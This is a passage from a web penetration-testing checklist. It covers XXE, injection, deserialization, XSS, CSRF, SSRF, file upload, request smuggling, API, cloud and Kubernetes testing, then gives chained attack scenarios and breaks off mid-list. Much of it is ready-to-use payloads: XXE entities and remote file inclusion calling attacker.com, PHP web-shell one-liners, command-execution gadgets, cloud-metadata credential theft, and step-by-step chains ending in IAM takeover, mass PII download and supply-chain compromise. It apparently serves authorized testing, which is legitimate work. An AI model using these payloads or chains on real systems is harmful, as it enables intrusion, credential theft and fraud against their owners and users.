- [ ] Blind (`<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/dtd">%xxe;]>`; OAST)
- [ ] SSRF via XXE (`<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">`)
- [ ] Billion laughs (`<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;...">` — DoS, if in scope)
- [ ] Parameter entities (`<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">%dtd;`)
- [ ] SVG upload (`<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`)
- [ ] DOCX/XLSX/PDF (inject in document XML)
- [ ] SOAP endpoint (inject in SOAP body)
- [ ] SAML (inject in SAML response)

**Payloads:**
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/dtd">%xxe;]>
```

**Tooling:** Burp, interactsh.

**Reporting:** File read → High/Critical; blind → High; SSRF metadata → Critical.

### 5.7 Other Injection
- [ ] LDAP (`*`, `)(`, `|`, `admin*`, `*)(uid=*`; `username=*)(uid=*))(|(uid=*&password=anything`)
- [ ] XPath (`' or '1'='1`, `'] | //* | //*['`)
- [ ] CRLF (`%0d%0a`, `%0a`, `\r\n`; `Location: /page%0d%0aSet-Cookie:session=attacker`)
- [ ] Header/SMTP (`email=victim@x.com%0d%0aBcc:attacker@x.com`)
- [ ] Log injection (`%0a[ERROR] Fake`)
- [ ] CSV injection (`=cmd|' /C calc'!A0`, `@SUM(1+1)*cmd|' /C calc'!A0`, `+cmd|' /C calc'!A0`)
- [ ] EL injection (Spring `${7*7}`, `${T(java.lang.Runtime).getRuntime().exec('id')}`)
- [ ] SSJS (Node `eval('require("child_process").exec("id")')`; vm escape `this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')`)
- [ ] XSLT (`<xsl:value-of select="system-property('xsl:version')"/>`, `document('/etc/passwd')`)
- [ ] LaTeX (`\input{/etc/passwd}`, `\write18{id}`)
- [ ] ReDoS (`^(a+)+$` with long input)
- [ ] GraphQL (`query{user(id:"1' OR '1'='1"){email}}`; batching)

### 5.8 Deserialization
- [ ] Java (`rO0AB` base64 / `AC ED 00 05` hex → `ysoserial CommonsCollections5 'id'`)
- [ ] PHP (`O:8:"stdClass"` → `phpggc Laravel/RCE1 system id`)
- [ ] Python pickle (`\x80\x04`)
- [ ] .NET (`ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "calc"`)
- [ ] Ruby Marshal (`Marshal.load`)
- [ ] Node node-serialize (`_$$ND_FUNC$$_`)
- [ ] YAML (`!!python/object/apply:os.system ["id"]`)

**Tooling:** ysoserial, PHPGGC, ysoserial.net.

**Reporting:** → Critical (RCE).

### 5.9 Prototype Pollution
- [ ] Client-side (`?__proto__[polluted]=yes`; `?constructor[prototype][polluted]=yes`)
- [ ] Server-side Node (`{"__proto__":{"polluted":"yes"}}`; `{"constructor":{"prototype":{"polluted":"yes"}}}`)
- [ ] DOM XSS gadget (`Object.prototype.innerHTML`)
- [ ] RCE gadget (`child_process`)

**Payloads:**
```
?__proto__[polluted]=yes
{"__proto__":{"polluted":"yes"}}
{"constructor":{"prototype":{"polluted":"yes"}}}
```

**Tooling:** Burp, DOM Invader.

**Reporting:** PP → Medium/High; PP→RCE → Critical.

---

## Block 6 — Client-Side

### 6.1 Objective
Exploit browser-side vulnerabilities: XSS, CSRF, clickjacking, CORS, postMessage, DOM issues.

### 6.2 Cross-Site Scripting (XSS)
- [ ] Reflected (HTML/attribute/JS/URL context)
- [ ] Stored (profile/comments/filename/PDF metadata)
- [ ] DOM-based (`location.hash`, `location.search`, `document.referrer`, `postMessage`)
- [ ] Blind (XSS Hunter in support tickets, contact forms, admin panels)
- [ ] mXSS (`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`)
- [ ] Filter bypass (encoding `%3Cscript%3E`, `&#60;script&#62;`, `\u003cscript\u003e`; case `<ScRiPt>`; polyglot; context break `"><script>alert(1)</script>`)
- [ ] XSS via upload (SVG `<script>`, HTML file, filename `<script>`)
- [ ] XSS via markdown (`[click](javascript:alert(1))`, `<img src=x onerror=alert(1)>`)
- [ ] XSS via rich text (DOMPurify bypass)
- [ ] XSS in error pages (`?error=<script>alert(1)</script>`)
- [ ] XSS via HTTP headers (UA reflected)

**Payloads:**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe src=javascript:alert(1)>
<details open ontoggle=alert(1)>
"><script>alert(1)</script>
javascript:alert(1)
```

**Tooling:** XSStrike, Dalfox, XSS Hunter, DOM Invader, Burp.

**Reporting:** Stored → High/Critical; reflected → Medium/High; DOM → Medium/High; blind → High.

### 6.3 Content Security Policy (CSP)
- [ ] Missing CSP
- [ ] `unsafe-inline` (inline scripts allowed)
- [ ] `unsafe-eval` (`eval()` allowed)
- [ ] Wildcard sources (`script-src *`, `script-src https:`)
- [ ] JSONP endpoints (`script-src https://trusted.com` with JSONP)
- [ ] CSP bypass via trusted CDN
- [ ] `report-uri` leakage
- [ ] `base-uri` bypass (`<base href="https://attacker.com">`)
- [ ] Nonce reuse (static/reused)

**Tooling:** Burp, CSP Evaluator (Google).

**Reporting:** Missing → Info/Low; weak → Medium (if XSS).

### 6.4 Cross-Site Request Forgery (CSRF)
- [ ] State-changing requests (POST/PUT/DELETE; CSRF token?)
- [ ] Token validation (remove; cross-session; static; predictable)
- [ ] SameSite bypass (`Lax` GET sends cookies; `None` no protection)
- [ ] JSON CSRF (`Content-Type: text/plain` with JSON)
- [ ] Login CSRF (force victim login as attacker)
- [ ] CSRF via GET (`GET /transfer?amount=1000&to=attacker`)
- [ ] Token reuse (twice; invalidated?)
- [ ] Token leakage (URL, Referer)

**Payloads:**
```html
<form action="https://target.com/transfer" method="POST">
  <input type="hidden" name="amount" value="1000">
  <input type="hidden" name="to" value="attacker">
</form>
<script>document.forms[0].submit()</script>
```

**Tooling:** Burp, CSRF PoC generator.

**Reporting:** Sensitive CSRF → High; login CSRF → Medium; GET CSRF → Medium.

### 6.5 Clickjacking
- [ ] X-Frame-Options missing/weak (`DENY`, `SAMEORIGIN`, absent)
- [ ] CSP `frame-ancestors` missing/weak
- [ ] Frame-busting bypass (sandbox)
- [ ] Drag-and-drop clickjacking
- [ ] Cursorjacking

**Payloads:**
```html
<iframe src="https://target.com/sensitive" style="opacity:0.5"></iframe>
```

**Reporting:** Sensitive → Medium.

### 6.6 Other Client-Side
- [ ] Open redirect (`?next=https://attacker.com`, `?return=//attacker.com`, `?redirect=`, `?url=`; bypass `target.com@attacker.com`, `target.com.attacker.com`, `//attacker.com`, `https:attacker.com`, `\/\/attacker.com`)
- [ ] postMessage (`window.postMessage('test','*')`; origin validation; XSS via `postMessage('<script>alert(1)</script>','*')`)
- [ ] CORS (`Origin: https://attacker.com` reflection; `null`; `Access-Control-Allow-Credentials: true` + wildcard; subdomain trust; regex bypass)
- [ ] Sensitive data in `localStorage`/`sessionStorage`/`IndexedDB`
- [ ] Client-side auth bypass (disable JS; admin routes; local state; hidden fields)
- [ ] SRI missing (`<script src="..." integrity>`)
- [ ] Third-party script risk (inventory; known vulnerable versions; supply chain)
- [ ] Tabnabbing (`target="_blank"` w/o `rel="noopener"`)
- [ ] Service Worker (`navigator.serviceWorker.register`; scope; cache poisoning)
- [ ] DOM clobbering (`<img name="config">` clobbers `window.config`; `<form id="config">` clobbers `document.config`)
- [ ] CSS injection (`input[value^="a"]{background:url(//attacker.com/a)}`)
- [ ] WebRTC IP leakage

---

## Block 7 — Server-Side & Business Logic

### 7.1 SSRF
- [ ] Internal services (`http://127.0.0.1`, `http://localhost`, `http://[::1]`, `http://0.0.0.0`, `http://127.1`, `http://2130706433`)
- [ ] Cloud metadata:
  - AWS: `http://169.254.169.254/latest/meta-data/`
  - GCP: `http://metadata.google.internal/computeMetadata/v1/` (`Metadata-Flavor: Google`)
  - Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (`Metadata: true`)
  - DigitalOcean: `http://169.254.169.254/metadata/v1/`
- [ ] Protocol smuggling (`gopher://`, `file://`, `dict://`, `ftp://`, `sftp://`)
- [ ] DNS rebinding (`rebind.network`)
- [ ] Redirect-based SSRF (`http://attacker.com/redirect?url=http://169.254.169.254/`)
- [ ] Blind SSRF (interactsh)
- [ ] Whitelist bypass:
  - Decimal IP: `http://2130706433`
  - IPv6: `http://[::ffff:127.0.0.1]`
  - URL parsing: `http://target.com@127.0.0.1`, `http://127.0.0.1#@target.com`
  - Redirect: `http://target.com/redirect?url=http://127.0.0.1`
- [ ] SSRF via file upload (URL import)
- [ ] SSRF via PDF generation (`<iframe src="http://169.254.169.254">`)
- [ ] SSRF via webhook (internal URL)

**Payloads:**
```
http://127.0.0.1
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/computeMetadata/v1/
http://2130706433
http://[::ffff:127.0.0.1]
http://target.com@127.0.0.1
gopher://127.0.0.1:6379/_INFO
```

**Tooling:** Burp Collaborator, interactsh, SSRFmap, Gopherus.

**Reporting:** Metadata → Critical; internal → High/Critical; blind → Medium.

### 7.2 Path Traversal / File Inclusion
- [ ] `../../../../etc/passwd`
- [ ] Encoded (`..%2f..%2f..%2fetc%2fpasswd`, `..%252f..%252f..%252fetc%252fpasswd`, `....//....//....//etc/passwd`)
- [ ] PHP wrappers (`php://filter/convert.base64-encode/resource=index.php`, `php://input`, `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+`)
- [ ] Null byte (`../../../../etc/passwd%00.png`)
- [ ] Absolute path (`/etc/passwd`, `C:\Windows\win.ini`)
- [ ] LFI→RCE:
  - Log poisoning (UA `<?php system($_GET['c']); ?>` → include `/var/log/apache2/access.log`)
  - `/proc/self/environ` (UA injection)
  - Session file (`/var/lib/php/sessions/sess_<id>`)
  - PHP filter chain (`php://filter/convert.iconv.UTF8.CSISO2022KR|.../resource=php://temp`)
- [ ] RFI (`?file=http://attacker.com/shell.php`)
- [ ] Traversal in download (`GET /download?file=../../../../etc/passwd`)
- [ ] Traversal in upload filename (`../../../../var/www/shell.php`)

**Payloads:**
```
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
....//....//....//etc/passwd
php://filter/convert.base64-encode/resource=index.php
php://input
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
../../../../etc/passwd%00.png
```

**Tooling:** Burp, ffuf, LFISuite.

**Reporting:** LFI → High; LFI→RCE → Critical; traversal → High; RFI → Critical.

### 7.3 File Upload
- [ ] Extension bypass (`.php5`, `.phtml`, `.php.jpg`, `.php%00.jpg`, `.php.`, `.pHp`, `.htaccess`)
- [ ] Content-Type bypass (`Content-Type: image/jpeg` with PHP content)
- [ ] Magic bytes (`GIF89a<?php system($_GET['c']); ?>`)
- [ ] Filename injection (`../../../../var/www/shell.php`, `shell.php%00.jpg`)
- [ ] SVG upload (`<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">`; XXE)
- [ ] ZIP upload (zip slip `../../../../etc/passwd`; zip bomb)
- [ ] ImageMagick (`push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://attacker.com/test.jpg"|id")'`)
- [ ] FFmpeg (HLS playlist injection)
- [ ] Stored XSS via filename (`<script>alert(1)</script>.jpg`)
- [ ] Web-accessible directory (access uploaded file)
- [ ] Double extension (`shell.jpg.php`)
- [ ] Null byte (`shell.php%00.jpg`)
- [ ] Polyglot (valid image + PHP)

**Payloads:**
```
shell.php
shell.php5
shell.phtml
shell.php.jpg
shell.php%00.jpg
GIF89a<?php system($_GET['c']); ?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
```

**Reporting:** Upload→RCE → Critical; SVG XSS → High; zip slip → High; filename XSS → Medium.

### 7.4 Host Header Injection
- [ ] Password reset poisoning (`Host: attacker.com`; reset link uses attacker host?)
- [ ] Web cache poisoning (`Host: attacker.com` with cacheable response)
- [ ] SSRF via host (`Host: 169.254.169.254`)
- [ ] Routing bypass (`Host: localhost`, `Host: 127.0.0.1`)
- [ ] Virtual host confusion (`Host: internal.target.com`)
- [ ] Absolute URL in request (`GET http://attacker.com/ HTTP/1.1` with `Host: target.com`)
- [ ] `X-Forwarded-Host` injection

**Payloads:**
```
Host: attacker.com
Host: 169.254.169.254
Host: localhost
X-Forwarded-Host: attacker.com
GET http://attacker.com/ HTTP/1.1
```

**Reporting:** Reset poisoning → High/Critical; cache poison → High; SSRF via host → High.

### 7.5 HTTP Request Smuggling
- [ ] CL.TE (`Content-Length: 13`, `Transfer-Encoding: chunked`, body `0\r\n\r\nSMUGGLED`)
- [ ] TE.CL (`Content-Length: 3`, `Transfer-Encoding: chunked`, body `8\r\nSMUGGLED\r\n0\r\n\r\n`)
- [ ] TE.TE (obfuscate: `Transfer-Encoding: xchunked`, `Transfer-Encoding : chunked`, duplicate headers)
- [ ] H2.CL (HTTP/2 `content-length: 0` + body)
- [ ] H2.TE (HTTP/2 `transfer-encoding: chunked`)
- [ ] Client-side desync (CSD) (`fetch` with `Content-Length: 0` + body)
- [ ] Header obfuscation (space before colon, tab, case variation)
- [ ] CRLF smuggling (`%0d%0a`)

**Tooling:** smuggler, HTTP Request Smuggler (Burp), h2cSmuggler.

**Reporting:** → Critical (cache poisoning, auth bypass).

### 7.6 Web Cache Poisoning & Deception
- [ ] Unkeyed headers (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`, `X-Original-URL`)
- [ ] Unkeyed parameters (`?utm_source=`, `?fbclid=`)
- [ ] Cache deception (`GET /account.css` — cacheable, returns account page)
- [ ] Fat GET (`GET /api/user` with body `{"id":123}`)
- [ ] Cache poisoning via response splitting (CRLF)
- [ ] Cache key normalization (`/path`, `/path/`, `/PATH`, `/path?`, `/path#`)
- [ ] CDN-specific (Cloudflare, Akamai, Fastly)

**Tooling:** Burp, Param Miner.

**Reporting:** Poison → High/Critical; deception → High.

### 7.7 Race Conditions
- [ ] TOCTOU (coupon, balance, vote)
- [ ] Double-spend (10 concurrent payments; balance negative?)
- [ ] Concurrent limit bypass (single-packet attack — Turbo Intruder)
- [ ] Rate-limit concurrency bypass (100 concurrent)
- [ ] Race in registration (duplicate username)
- [ ] Race in password reset (multiple resets)
- [ ] Race in file upload (multiple uploads)

**Tooling:** Burp Turbo Intruder.

**Reporting:** → High (financial impact).

### 7.8 Business Logic
- [ ] Price manipulation (negative, decimal `0.01`, currency confusion USD vs JPY)
- [ ] Quantity manipulation (negative, overflow `99999999`)
- [ ] Workflow bypass (skip payment, skip verification, skip approval)
- [ ] Coupon/discount abuse (stacking, reuse, expired)
- [ ] Refund abuse (refund without purchase, double refund)
- [ ] Inventory manipulation (negative inventory, oversell)
- [ ] Referral/rewards abuse (self-referral, fake accounts)
- [ ] Trial period reset (delete account, re-register)
- [ ] Feature flag tampering (`{"premium":true}`)
- [ ] Cart/wishlist manipulation (add item not for sale)
- [ ] Approval workflow bypass (call final endpoint directly)
- [ ] Subscription downgrade/upgrade abuse (upgrade without payment)
- [ ] Gift card abuse (predictable codes, reuse)
- [ ] Loyalty points manipulation (negative, transfer to self)
- [ ] Voting/rating manipulation (multiple votes, negative)
- [ ] Account deletion bypass (delete without confirmation)
- [ ] Data export abuse (mass export of other users' data)
- [ ] TOCTOU (change price after adding to cart)

**Reporting:** → High/Critical (financial impact).

### 7.9 Rate Limiting
- [ ] Login/OTP/reset (100 requests; 429/403)
- [ ] API per-user/IP/key
- [ ] Bypass via headers (`X-Forwarded-For: 1.2.3.4`, `X-Real-IP`)
- [ ] Bypass via IP rotation (proxy pool)
- [ ] Bypass via case variation (`Admin` vs `admin`)
- [ ] Bypass via param pollution (`?id=1&id=2`)
- [ ] Bypass via HTTP/2 multiplexing (single connection, multiple streams)

**Reporting:** Login no limit → Medium; OTP no limit → High; bypass → Medium/High.

### 7.10 Server Configuration
- [ ] Dependency vulnerabilities (`npm audit`, OWASP Dependency-Check, Snyk, Trivy)
- [ ] Debug mode (`/debug`, `/console`, stack traces)
- [ ] Backup files (`.git`, `.svn`, `*.zip`, `*.sql`)
- [ ] Server version (`Server: Apache/2.4.49` → CVE-2021-41773)
- [ ] Directory listing (`Index of /`)
- [ ] Security headers (HSTS, X-Content-Type-Options, Referrer-Policy, Permissions-Policy)
- [ ] Default pages (`/phpinfo.php`, `/test.php`, `/server-status`)
- [ ] Unnecessary services (admin panels, debug endpoints)
- [ ] CORS misconfiguration
- [ ] TLS/SSL misconfiguration

**Tooling:** nuclei, nikto, testssl.sh, Trivy, Snyk.

**Reporting:** Outdated CVE → High/Critical; debug → Medium/High; backup → High.

---

## Block 8 — API

### 8.1 Documentation & Discovery
- [ ] Swagger/OpenAPI (`/swagger.json`, `/openapi.json`, `/api-docs`, `/v2/api-docs`, `/swagger-ui.html`)
- [ ] Postman collections (`/postman.json`, `/collection.json`)
- [ ] GraphQL (`/graphql`, `/graphiql`, `/altair`, `/playground`)
- [ ] API versioning (`/v1/`, `/v2/`, `/v3/`, `/beta/`, `/internal/`)
- [ ] Deprecated endpoints (old versions functional?)
- [ ] Shadow APIs (from JS analysis)

**Tooling:** ffuf, Kiterunner, Burp, Postman.

**Reporting:** Swagger prod → Low/Medium; deprecated → Medium/High.

### 8.2 GraphQL
- [ ] Introspection (`query{__schema{types{name,fields{name}}}}`)
- [ ] Field suggestions (send invalid field)
- [ ] Query depth (`query{user{posts{comments{user{posts{...}}}}}}` — DoS)
- [ ] Query complexity (large query)
- [ ] Batching (`[{"query":"..."},{"query":"..."}]` — brute-force, 2FA bypass)
- [ ] Alias batching (`query{ a:login(user:"admin",pass:"1") b:login(user:"admin",pass:"2") }`)
- [ ] Directive injection (`@include(if:true)`, `@skip(if:false)`)
- [ ] Mutation authorization (as different roles)
- [ ] Field-level authorization (`user(id:123){email, ssn, role}` as regular user)
- [ ] GraphQL injection (`query{user(id:"1' OR '1'='1"){email}}`)
- [ ] GraphQL IDOR (`query{node(id:"1"){...}}`)

**Tooling:** graphql-cop, clairvoyance, InQL, Burp.

**Reporting:** Introspection → Low/Medium; batching bypass → High; field-level auth → High/Critical.

### 8.3 REST
- [ ] BOPLA (`GET /api/user/123` returns `email`, `ssn`, `role` — excessive)
- [ ] Mass assignment (`PUT /api/user` with `{"role":"admin"}`)
- [ ] Improper inventory (`/v1/` less secure)
- [ ] Unsafe third-party API (trusts responses)
- [ ] HTTP method override (`X-HTTP-Method-Override: DELETE`)
- [ ] Content-Type confusion (JSON to XML endpoint)
- [ ] Rate limiting (per key/user/IP)
- [ ] Pagination abuse (`?limit=999999`, `?offset=-1`)
- [ ] Filter/sort injection (`?sort=password`, `?filter={"$ne":null}`)
- [ ] Export endpoints (CSV/PDF injection, mass exfiltration)
- [ ] API key leakage (URL, logs, JS, git)
- [ ] API key scope (read-only key doing writes)

**Tooling:** Burp, Postman, Kiterunner.

**Reporting:** BOPLA → High; mass assignment → Critical; key leakage → High.

### 8.4 Webhooks
- [ ] Signature validation (remove; change payload; replay)
- [ ] Timestamp validation (replay old webhook)
- [ ] URL injection (SSRF)
- [ ] Secret leakage (response, logs)

**Reporting:** No signature → High; replay → Medium.

### 8.5 WebSocket
- [ ] Origin validation (`Origin: https://attacker.com`)
- [ ] Handshake auth (connect without auth)
- [ ] Per-message auth (message as different user)
- [ ] CSWSH (cross-site WebSocket hijacking)
- [ ] Message injection
- [ ] Rate limiting (1000 messages)

**Tooling:** Burp, websocat.

**Reporting:** No origin → High; no auth → Critical.

### 8.6 gRPC
- [ ] Reflection (`grpcurl -plaintext target.com:443 list`)
- [ ] Method authorization (call without auth)
- [ ] Message size (large message)
- [ ] Metadata injection

**Tooling:** grpcurl, grpcui.

**Reporting:** No auth → Critical; reflection → Low.

---

## Block 9 — Cloud & Infrastructure

### 9.1 Storage
- [ ] S3 public read (`aws s3 ls s3://bucket-name --no-sign-request`)
- [ ] S3 public write (`aws s3 cp test.txt s3://bucket-name/ --no-sign-request`)
- [ ] Bucket listing (`https://bucket-name.s3.amazonaws.com/`)
- [ ] ACL (`aws s3api get-bucket-acl --bucket bucket-name`)
- [ ] Bucket name prediction (`target-assets`, `target-backup`, `target-dev`)
- [ ] Presigned URL abuse (long expiry, scope)

**Tooling:** aws-cli, s3scanner, GrayhatWarfare.

**Reporting:** Write → Critical; read+PII → Critical; read → Medium.

### 9.2 IAM & Identity
- [ ] Privilege escalation (`enumerate-iam`, Pacu)
- [ ] Over-permissive roles (`aws iam list-attached-role-policies`)
- [ ] Cross-account trust (`aws sts assume-role`)
- [ ] Service account key leakage (git, env)

**Tooling:** Pacu, enumerate-iam, CloudFox, ScoutSuite.

**Reporting:** Privesc → Critical.

### 9.3 Compute & Metadata
- [ ] Metadata service (`curl http://169.254.169.254/latest/meta-data/`)
- [ ] IMDSv1 vs v2 (v1 enabled?)
- [ ] Exposed credentials (env vars, config files, JS)

**Reporting:** Metadata → Critical.

### 9.4 CI/CD Pipeline
- [ ] Secrets in build logs
- [ ] Unprotected build triggers (trigger without auth)
- [ ] Artifact tampering
- [ ] GitHub Actions `pull_request_target` abuse
- [ ] Dependency confusion (publish malicious package)
- [ ] Self-hosted runner compromise

**Reporting:** Secrets → Critical; tampering → Critical.

### 9.5 Containers & Kubernetes
- [ ] API server exposed (`curl https://k8s.target.com:6443`)
- [ ] Dashboard exposed (`/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/`)
- [ ] etcd exposed (`curl https://etcd.target.com:2379/v2/keys/`)
- [ ] Container escape (`/var/run/docker.sock`, privileged containers)
- [ ] SA token (`/var/run/secrets/kubernetes.io/serviceaccount/token`)

**Tooling:** kube-hunter, kube-bench, Peirates.

**Reporting:** API exposed → Critical; escape → Critical.

### 9.6 Serverless
- [ ] Function URL auth (`AuthType: NONE`)
- [ ] Env var leakage
- [ ] Event injection

**Reporting:** No auth → Critical.

### 9.7 CDN & Edge
- [ ] Origin exposure
- [ ] Cache poisoning
- [ ] Edge function injection
- [ ] WAF bypass

---

## Block 10 — Cryptography & Data Protection

### 10.1 Transport Security
- [ ] TLS config (`testssl.sh --full`; protocols, ciphers, cert)
- [ ] HSTS (`Strict-Transport-Security`; max-age, includeSubDomains, preload)
- [ ] Mixed content (HTTP on HTTPS)
- [ ] Certificate pinning (mobile; bypass with Frida)

**Reporting:** TLS 1.0/1.1 → Medium; weak ciphers → Medium; no HSTS → Low.

### 10.2 Secrets & Keys
- [ ] Hardcoded secrets (trufflehog, gitleaks on source/JS/mobile)
- [ ] Weak hashing (MD5, SHA1, no salt)
- [ ] Predictable tokens (entropy analysis)
- [ ] Key management (rotation, exposure)
- [ ] JWT signing key strength (hashcat)
- [ ] PRNG (`Math.random()` for tokens)

**Reporting:** Hardcoded secret → High/Critical; weak hash → High; predictable token → Critical.

### 10.3 Data Protection
- [ ] Encryption at rest (scope permitting)
- [ ] PII exposure (responses, logs, error pages)
- [ ] Cookie flags (Secure, HttpOnly, SameSite)
- [ ] Padding oracle (CBC)
- [ ] Data retention policy
- [ ] Backup encryption

**Reporting:** PII exposure → High/Critical; padding oracle → High.

---

## Block 11 — Detection & Response (Purple Team)

### 11.1 Objective
Validate blue team detects and responds to attacks.

### 11.2 Procedures
- [ ] Attack attempts logged (WAF logs, SIEM)
- [ ] Alerting (trigger known-bad payload `' OR 1=1--`; alert fires?)
- [ ] WAF reaction time (request → block)
- [ ] Blue team MTTD/MTTR
- [ ] EDR/IDS coverage
- [ ] Log retention (required period)
- [ ] IR playbook validation (simulated incident)
- [ ] SOC escalation path
- [ ] Detection coverage (map findings to MITRE ATT&CK; TTPs detected?)

**Tooling:** Atomic Red Team, Caldera.

**Reporting:** Detection gaps → Medium/High; slow response → Medium.

---

## Block 12 — Reporting & Post-Engagement

### 12.1 Findings Documentation
- [ ] CVSS 3.1/4.0 (base + environmental)
- [ ] CWE mapping
- [ ] OWASP Top 10 / API Top 10 mapping
- [ ] Reproduction steps (numbered; request/response; screenshot; video)
- [ ] PoC (minimal, safe, reproducible)
- [ ] Business impact (technical + business language)
- [ ] Remediation (specific, actionable, code examples)
- [ ] Risk prioritization (Critical → Informational)
- [ ] Attack narrative / kill chain
- [ ] Chained findings documented (Low + Low = Critical)

### 12.2 Report Structure
- [ ] Executive summary (non-technical, 1-2 pages)
- [ ] Methodology & scope (tools, timeline, test accounts)
- [ ] Findings (detailed, sorted by severity)
- [ ] Appendix (scope, tools, timeline, test accounts, evidence)
- [ ] Remediation roadmap (short 1 week / mid 1 month / long 3 months)
- [ ] Risk matrix (likelihood × impact)

### 12.3 Post-Engagement
- [ ] Data destruction certificate (PII deleted)
- [ ] Evidence cleanup (screenshots, logs)
- [ ] Retest offer & SLA (e.g., 30 days)
- [ ] Debrief meeting (≤5 business days)
- [ ] Lessons learned (internal)
- [ ] Client satisfaction survey

### 12.4 Reporting Cadence
- [ ] Critical → immediate (≤1h)
- [ ] High → ≤24h
- [ ] Full report → ≤5 business days

---

## Part 3 — Combined Impact Chains

### Chain A — Anonymous to Admin (Auth + Authz + Injection)
- [ ] Username enumeration (Low) — login response length difference
- [ ] No rate limit on reset (Medium) — 100 requests
- [ ] Predictable reset token (Medium) — 6-digit numeric, no expiry
- [ ] IDOR `/api/user/{id}` (High) — no ownership check
- [ ] Mass assignment `role=admin` (Critical) — `PUT /api/user/{id}` accepts `role`

**Chain:**
```
Step 1: Enumerate admin email via login response length
Step 2: Trigger password reset (no rate limit)
Step 3: Brute-force 6-digit token (1M combos, ~16h at 10 req/s)
Step 4: Reset admin password → login as admin
        OR: IDOR read admin user object → get email → reset
Step 5: Mass assignment to set role=admin on own account
```
**Combined:** Full admin takeover → data exfiltration, config change, persistence.  
**Business impact:** Regulatory breach notification, reputational damage, ransom.

### Chain B — OAuth → ATO → Supply Chain
- [ ] OAuth redirect_uri subdomain bypass (Medium) — `target.com.attacker.com`
- [ ] Authorization code reusable (High)
- [ ] JWT `role` trusted from token (High)
- [ ] CI/CD secrets in build logs (Critical)

**Chain:**
```
Step 1: Phish developer with crafted /authorize URL (subdomain bypass)
Step 2: Capture code on attacker.com
Step 3: Exchange code (reusable) → access_token + id_token
Step 4: Forge JWT with role=admin (claim trusted) → internal admin API
Step 5: Read CI/CD build logs → extract deploy keys
Step 6: Push malicious commit → supply chain compromise
```
**Combined:** Supply chain attack; downstream customers compromised.  
**Business impact:** Legal liability across customers, contract termination, NIS2/DORA exposure.

### Chain C — Smuggling → Cache Poison → Mass XSS
- [ ] CL.TE smuggling (Critical)
- [ ] Cache ignores response body (High)
- [ ] Stored XSS in public page (Medium)

**Chain:**
```
Step 1: Smuggle GET /static/app.js with XSS body
Step 2: Cache stores poisoned response
Step 3: All users loading app.js execute attacker JS → steal session cookies
Step 4: Use stolen admin session → admin panel
```
**Combined:** Mass session hijack; wormable XSS; full user base compromise.  
**Business impact:** Mass ATO, GDPR Art. 32 breach, brand damage.

### Chain D — SSRF → Metadata → IAM → S3 PII
- [ ] SSRF in image import (High)
- [ ] IMDSv1 enabled (Critical)
- [ ] Over-permissive IAM role (Critical)
- [ ] S3 PII readable by role (Critical)

**Chain:**
```
Step 1: SSRF fetch http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
Step 2: Obtain temporary AWS creds
Step 3: Enumerate IAM → find s3:GetObject + iam:AttachRolePolicy
Step 4: Attach AdministratorAccess to self
Step 5: List/download S3 buckets → customer PII
```
**Combined:** Full AWS compromise + mass PII breach.  
**Business impact:** Catastrophic data breach, GDPR fines (up to 4% global turnover), class action.

### Chain E — IDOR + Race → Financial Fraud
- [ ] IDOR in `/api/transfer` (High) — `from_account` not validated
- [ ] TOCTOU balance check (High)
- [ ] No idempotency key (Medium)

**Chain:**
```
Step 1: Identify attacker account A (balance 0), victim V (balance 1000)
Step 2: Send 50 concurrent transfers A→V of 1000 each (IDOR uses V as source)
Step 3: Balance check runs before debit → all 50 pass
Step 4: Victim debited 50,000; attacker credited 50,000
```
**Combined:** Direct financial theft.  
**Business impact:** Financial loss, PSD2, customer trust.

### Chain F — Pre-ATO + Reset + MFA Bypass
- [ ] Pre-ATO (High) — register victim email, no verification
- [ ] Reset accepts unverified email (Medium)
- [ ] MFA disable lacks re-auth (High)

**Chain:**
```
Step 1: Register victim@x.com with attacker password (no verification)
Step 2: Victim logs in via Google OAuth → app links to attacker account
Step 3: Attacker logs in with password → victim's linked data
Step 4: Disable victim's MFA via /mfa/disable (no re-auth) → persistent access
```
**Combined:** Persistent ATO.  
**Business impact:** Long-term espionage, data theft, compliance breach.

### Chain G — JWT jku + Open Redirect
- [ ] Open redirect on provider (Medium)
- [ ] JWT `jku` not whitelisted (High)

**Chain:**
```
Step 1: Host malicious JWKS at attacker.com/jwks.json
Step 2: Set jku=https://target.com/redirect?url=https://attacker.com/jwks.json
Step 3: Sign forged token with attacker key → server fetches JWKS via redirect → validates
Step 4: Forge admin token → full admin access
```
**Combined:** Complete auth bypass.  
**Business impact:** Full platform compromise.

### Chain H — SSTI → RCE → Container Escape → K8s
- [ ] SSTI (Critical) — Jinja2 report generator
- [ ] Privileged container (High)
- [ ] K8s API reachable + SA cluster-admin (Critical)

**Chain:**
```
Step 1: SSTI → RCE in container
Step 2: /var/run/docker.sock or privileged → escape to node
Step 3: Read /var/run/secrets/kubernetes.io/serviceaccount/token
Step 4: Use SA token (cluster-admin) → kubectl get secrets -A → cloud creds
Step 5: Pivot to cloud → full compromise
```
**Combined:** Full infrastructure takeover.  
**Business impact:** Multi-tenant breach, total loss of control.

### Chain I — Cache Deception + IDOR → Mass PII
- [ ] Cache deception (Medium) — `/api/user/123/profile.css` cached
